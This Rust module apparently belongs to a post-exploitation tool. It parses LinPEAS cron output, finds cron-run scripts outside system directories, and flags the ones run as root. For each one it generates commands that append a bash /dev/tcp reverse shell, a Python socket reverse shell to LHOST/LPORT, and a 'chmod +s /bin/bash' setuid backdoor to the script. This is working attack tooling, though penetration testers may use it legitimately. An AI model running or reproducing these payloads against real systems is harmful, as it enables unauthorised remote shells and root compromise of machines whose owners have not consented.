//! Analyze cron job findings from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;
use crate::util::first_token;

fn schedule_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    // 5 cron fields, user, command — anchored at line start (Python re.match).
    RE.get_or_init(|| {
        Regex::new(r"^((?:[\d*/,\-]+\s+){4}[\d*/,\-]+)\s+(\S+)\s+(\S.*)").unwrap()
    })
}

fn prefix_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    // Strip file-path prefix like "/etc/cron.d/foo: " or "crontab: "
    RE.get_or_init(|| Regex::new(r"^[^:]+:\s+").unwrap())
}

#[derive(Clone, Debug)]
pub struct CronJob {
    pub schedule: String,
    pub user: String,
    pub command: String,
}

#[derive(Clone, Debug)]
pub struct WritableScript {
    pub script: String,
    pub schedule: String,
    pub user: String,
}

/// Extract cron jobs from a LinPEAS cron section.
pub fn parse_cron_section(section_text: &str) -> Vec<CronJob> {
    let mut jobs: Vec<CronJob> = Vec::new();
    let mut seen: Vec<(String, String, String)> = Vec::new();

    for raw_line in section_text.lines() {
        let mut line = raw_line.trim().to_string();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        line = prefix_re().replace(&line, "").into_owned();
        let Some(m) = schedule_re().captures(&line) else {
            continue;
        };
        let schedule = m[1].trim().to_string();
        let user = m[2].trim().to_string();
        let command = m[3].trim().to_string();
        let key = (schedule.clone(), user.clone(), command.clone());
        if seen.contains(&key) {
            continue;
        }
        seen.push(key);
        jobs.push(CronJob {
            schedule,
            user,
            command,
        });
    }
    jobs
}

/// Return targets for cron jobs whose command is an absolute script path.
pub fn find_writable_scripts(cron_jobs: &[CronJob]) -> Vec<WritableScript> {
    const SYSTEM_DIRS: [&str; 7] = [
        "/bin/",
        "/sbin/",
        "/usr/bin/",
        "/usr/sbin/",
        "/usr/lib/",
        "/lib/",
        "/snap/",
    ];
    let mut targets: Vec<WritableScript> = Vec::new();
    let mut seen: Vec<(String, String, String)> = Vec::new();

    for job in cron_jobs {
        let binary = first_token(&job.command);
        if !binary.starts_with('/') {
            continue;
        }
        if SYSTEM_DIRS.iter().any(|d| binary.starts_with(d)) {
            continue;
        }
        let key = (
            binary.to_string(),
            job.schedule.clone(),
            job.user.clone(),
        );
        if seen.contains(&key) {
            continue;
        }
        seen.push(key);
        targets.push(WritableScript {
            script: binary.to_string(),
            schedule: job.schedule.clone(),
            user: job.user.clone(),
        });
    }
    targets
}

/// Generate exploitation commands for a writable cron script.
pub fn generate_commands(script_path: &str) -> Vec<String> {
    generate_commands_with(script_path, "LHOST", "LPORT")
}

pub fn generate_commands_with(script_path: &str, lhost: &str, lport: &str) -> Vec<String> {
    vec![
        format!("echo 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1' >> {script_path}"),
        format!(
            "echo 'python3 -c \\'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])\\'' >> {script_path}"
        ),
        format!("echo 'chmod +s /bin/bash' >> {script_path}"),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    let jobs = parse_cron_section(section_text);
    let targets = find_writable_scripts(&jobs);

    // Deduplicate by script path — keep the highest-privilege entry
    let mut seen_scripts: Vec<(String, Finding)> = Vec::new();
    for t in targets {
        let severity = if t.user == "root" { "HIGH" } else { "MEDIUM" };
        let make = |sev: &str| Finding {
            script: Some(t.script.clone()),
            schedule: Some(t.schedule.clone()),
            run_as: Some(t.user.clone()),
            severity: sev.to_string(),
            ftype: "cron".to_string(),
            commands: generate_commands(&t.script),
            ..Default::default()
        };
        if let Some((_, existing)) = seen_scripts.iter_mut().find(|(s, _)| *s == t.script) {
            if severity == "HIGH" && existing.severity != "HIGH" {
                *existing = make("HIGH");
            }
        } else {
            seen_scripts.push((t.script.clone(), make(severity)));
        }
    }

    seen_scripts.into_iter().map(|(_, f)| f).collect()
}
